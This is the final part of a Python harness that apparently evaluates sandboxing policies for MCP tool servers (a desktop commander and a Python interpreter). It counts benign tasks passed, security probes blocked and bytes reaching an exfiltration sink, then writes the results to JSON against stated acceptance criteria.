        f"R1_intra_proj_blocked={residual['R1_intra_project_write_blocked']} | "
        f"p50={pct(latencies,50)}ms p95={pct(latencies,95)}ms | exfil_sink={exfil_delta}B",
        flush=True,
    )
    return {
        "server": "S17_py_interp",
        "regime": regime,
        "benign_passed": benign_pass,
        "benign_total": len(benign),
        "security_blocked": sec_pass,
        "security_total": len(sec),
        "benign_detail": benign,
        "security_detail": sec,
        "security_raw_probe": pj,
        "x6_policy_reason": r_x6,
        "exfil_sink_delta_bytes": exfil_delta,
        "residual_boundary": residual,
        "latency_p50_ms": pct(latencies, 50),
        "latency_p95_ms": pct(latencies, 95),
        "stats": st,
    }


def main() -> None:
    assert os.getuid() == 1000, f"Must run unprivileged uid=1000 (got {os.getuid()})"
    here = Path(__file__).resolve().parent
    fuse_bin = here / "s2c_windowed_fuse"
    net_sup_bin = Path.home() / "stage_2a_mcpguard" / "s2_net_supervisor"
    assert fuse_bin.exists(), f"Missing {fuse_bin}"
    assert net_sup_bin.exists(), f"Missing {net_sup_bin}"

    work_base = Path(tempfile.mkdtemp(prefix="stage2c_"))
    exfil_sink = ExfilSinkServer()
    s8_results: Dict[str, Any] = {}
    s17_results: Dict[str, Any] = {}
    try:
        for reg in REGIMES:
            s8_results[reg] = run_s8_regime(reg, work_base, fuse_bin, net_sup_bin, exfil_sink)
        for reg in REGIMES:
            s17_results[reg] = run_s17_regime(reg, work_base, fuse_bin, net_sup_bin, exfil_sink)
    finally:
        exfil_sink.stop()

    # Core acceptance assertions for Stage 2C:
    # 1. Static_Exact_Union fails cross-boundary secret/output/idle isolation
    # 2. Windowed_CodeExec_Deny blocks 100% security but breaks file-touching benign dev tasks
    # 3. Windowed_Param_Scoped_RW achieves 100% benign dev utility (7/7 S8, 4/4 S17) AND 100% cross-boundary security (7/7 S8, 6/6 S17)
    s8_rw = s8_results["Windowed_Param_Scoped_RW"]
    s17_rw = s17_results["Windowed_Param_Scoped_RW"]
    s8_deny = s8_results["Windowed_CodeExec_Deny"]
    s17_deny = s17_results["Windowed_CodeExec_Deny"]
    s8_static = s8_results["Static_Exact_Union"]
    s17_static = s17_results["Static_Exact_Union"]

    all_passed = (
        s8_rw["benign_passed"] == s8_rw["benign_total"]
        and s8_rw["security_blocked"] == s8_rw["security_total"]
        and s17_rw["benign_passed"] == s17_rw["benign_total"]
        and s17_rw["security_blocked"] == s17_rw["security_total"]
        and s8_deny["security_blocked"] == s8_deny["security_total"]
        and s17_deny["security_blocked"] == s17_deny["security_total"]
        and s8_static["security_blocked"] < s8_static["security_total"]
        and s17_static["security_blocked"] < s17_static["security_total"]
    )

    out = {
        "timestamp": time.strftime("%Y-%m-%dT%H:%M:%S%z"),
        "kernel": os.uname().release,
        "uid": os.getuid(),
        "all_passed": all_passed,
        "s8_desktop_commander": s8_results,
        "s17_py_interp": s17_results,
    }
    out_path = here / "stage2c_results.json"
    out_path.write_text(json.dumps(out, indent=2, ensure_ascii=False), encoding="utf-8")
    print(f"\n=== STAGE 2C ALL_PASSED={all_passed} ===\nSaved: {out_path}", flush=True)
    sys.exit(0 if all_passed else 1)


if __name__ == "__main__":
    main()
